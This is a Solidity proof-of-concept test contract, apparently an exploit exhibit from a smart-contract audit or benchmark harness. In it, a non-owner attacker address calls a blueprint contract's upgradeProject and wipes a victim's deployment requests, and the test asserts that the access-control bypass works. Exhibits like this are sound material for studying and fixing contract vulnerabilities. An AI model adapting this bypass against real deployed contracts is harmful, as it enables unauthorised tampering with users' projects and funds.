// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_219_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment();
        _setupVictim(victim);
        _createAgent(victim);

        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(projectId);
        assertEq(beforeIds.length, 1, "deployment request missing before attack");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        (, , bytes32[] memory afterIds) = blueprint.getProjectInfo(projectId);
        assertEq(afterIds.length, 0, "deployment request was not reset");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address victim) private {
        vm.prank(victim);
        blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
    }
}
